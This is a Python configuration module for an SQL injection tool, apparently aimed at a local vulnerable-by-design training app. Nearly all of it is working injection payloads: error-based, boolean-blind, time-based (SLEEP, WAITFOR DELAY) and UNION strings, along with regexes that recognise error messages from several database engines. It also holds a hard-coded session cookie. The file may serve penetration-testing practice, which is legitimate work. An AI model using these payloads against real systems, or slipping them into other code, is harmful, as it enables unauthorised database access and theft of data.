"""Default configuration for the SQL injection tool."""

# Default target URL
DEFAULT_URL = "http://127.0.0.1/vulnerabilities/sqli/?id=1&Submit=%E6%8F%90%E4%BA%A4#"

# Default cookies for authentication
DEFAULT_COOKIES = {
    "PHPSESSID": "lsvcaujp617dj5r2dgcp5l7pmv",
    "security": "low",
}

# HTTP settings
TIMEOUT = 15
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/120.0.0.0 Safari/537.36"
)

# Time-based injection sleep duration (seconds)
TIME_SLEEP = 5

# Error-based injection payloads
ERROR_PAYLOADS = [
    "'",
    '"',
    "' OR '1'='1",
    "1' AND 1=1-- -",
    "1' AND 1=2-- -",
    "1' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT "
    "(SELECT CONCAT(0x7e,0x27,CAST(DATABASE() AS NCHAR),0x27,0x7e)) "
    "FROM INFORMATION_SCHEMA.TABLES LIMIT 0,1),FLOOR(RAND(0)*2))x "
    "FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)-- -",
]

# Boolean-based blind payloads
BOOLEAN_PAYLOADS = [
    ("1' AND 1=1-- -", "1' AND 1=2-- -"),
    ("1' AND 'a'='a", "1' AND 'a'='b"),
    ("1 AND 1=1-- -", "1 AND 1=2-- -"),
    ("1' OR '1'='1", "1' OR '1'='2"),
]

# Time-based blind payloads
TIME_PAYLOADS = [
    "1' AND SLEEP({sleep})-- -",
    "1' AND (SELECT * FROM (SELECT SLEEP({sleep}))a)-- -",
    "1' WAITFOR DELAY '0:0:{sleep}'-- -",
    "1' AND (SELECT COUNT(*) FROM INFORMATION_SCHEMA.TABLES A, "
    "INFORMATION_SCHEMA.TABLES B, INFORMATION_SCHEMA.TABLES C)=1 "
    "AND SLEEP({sleep})-- -",
]

# UNION injection payloads
UNION_PAYLOADS = [
    "' UNION SELECT ",
    "' UNION ALL SELECT ",
    "1' UNION SELECT ",
    "1' UNION ALL SELECT ",
    "') UNION SELECT ",
    "1') UNION SELECT ",
    '" UNION SELECT ',
]

# Database error signatures (regex patterns)
DB_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_.*",
    r"MySQLSyntaxErrorException",
    r"valid MySQL result",
    r"PostgreSQL.*ERROR",
    r"Warning.*\Wpg_.*",
    r"valid PostgreSQL result",
    r"SQLite/JDBCDriver",
    r"SQLite.Exception",
    r"System\.Data\.SQLite\.SQLiteException",
    r"Microsoft OLE DB Provider for SQL Server",
    r"Unclosed quotation mark after the character string",
    r"Microsoft SQL Native Client error '[0-9a-fA-F]{8}",
    r"ODBC SQL Server Driver",
    r"SQLServer JDBC Driver",
    r"Oracle error",
    r"Oracle.*Driver",
    r"Warning.*\Woci_.*",
    r"Warning.*\Wora_.*",
    r"quoted string not properly terminated",
]
